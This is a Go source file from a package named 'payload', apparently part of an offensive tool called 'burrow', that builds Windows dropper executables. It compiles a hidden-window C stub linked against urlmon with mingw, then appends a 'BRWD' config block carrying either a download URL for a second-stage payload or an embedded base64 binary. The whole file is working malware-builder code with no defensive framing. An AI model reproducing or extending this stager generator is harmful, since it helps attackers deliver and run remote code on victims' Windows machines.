package payload

import (
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

const (
	binConfigMagic  = "BRWD"
	binModeDownload = 0x01
	binModeEmbedded = 0x02
)

type binConfig struct {
	mode        byte
	downloadURL string
	embedData   []byte
}

func generateBIN(cfg Config) ([]byte, error) {
	if cfg.Server == "" && cfg.Embed == "" {
		return nil, fmt.Errorf("--server or --embed is required for BIN payloads")
	}

	template, err := getEXETemplate()
	if err != nil {
		return nil, fmt.Errorf("load EXE template: %w", err)
	}

	bc := binConfig{}
	if cfg.Embed != "" {
		b64, err := loadEmbeddedBinary(cfg.Embed)
		if err != nil {
			return nil, err
		}
		bc.mode = binModeEmbedded
		bc.embedData = []byte(b64)
	} else {
		bc.mode = binModeDownload
		bc.downloadURL = downloadURL(cfg)
	}

	payload := append([]byte{}, template...)
	configBlock := buildBINConfig(bc)
	payload = append(payload, configBlock...)

	return payload, nil
}

func buildBINConfig(dc binConfig) []byte {
	buf := make([]byte, 0, 2048)
	buf = append(buf, binConfigMagic...)
	buf = append(buf, dc.mode)

	switch dc.mode {
	case binModeDownload:
		urlBytes := []byte(dc.downloadURL)
		lenBuf := make([]byte, 2)
		binary.LittleEndian.PutUint16(lenBuf, uint16(len(urlBytes)))
		buf = append(buf, lenBuf...)
		buf = append(buf, urlBytes...)
	case binModeEmbedded:
		lenBuf := make([]byte, 4)
		binary.LittleEndian.PutUint32(lenBuf, uint32(len(dc.embedData)))
		buf = append(buf, lenBuf...)
		buf = append(buf, dc.embedData...)
	}

	return buf
}

func getEXETemplate() ([]byte, error) {
	if len(exeTemplateData) > 0 {
		return exeTemplateData, nil
	}

	goBin, err := exec.LookPath("go")
	if err != nil {
		return nil, fmt.Errorf("EXE template not embedded and go not found: %w", err)
	}

	out, err := exec.Command(goBin, "env", "GOMOD").Output()
	if err != nil {
		return nil, fmt.Errorf("find module root: %w", err)
	}
	modRoot := filepath.Dir(string(out[:len(out)-1]))

	stubDir := filepath.Join(modRoot, "internal", "payload", "exestub")
	cFile := filepath.Join(stubDir, "exe_main.c")
	outFile := filepath.Join(stubDir, "burrow_template.exe")

	mingw := "x86_64-w64-mingw32-gcc"
	if _, err := exec.LookPath(mingw); err != nil {
		return nil, fmt.Errorf("x86_64-w64-mingw32-gcc not found: install mingw-w64-gcc")
	}

	cmd := exec.Command(mingw, "-s", "-O2", "-mwindows",
		"-o", outFile, cFile, "-lurlmon", "-lkernel32")
	if out, err := cmd.CombinedOutput(); err != nil {
		return nil, fmt.Errorf("compile EXE template: %w\n%s", err, string(out))
	}

	return os.ReadFile(outFile)
}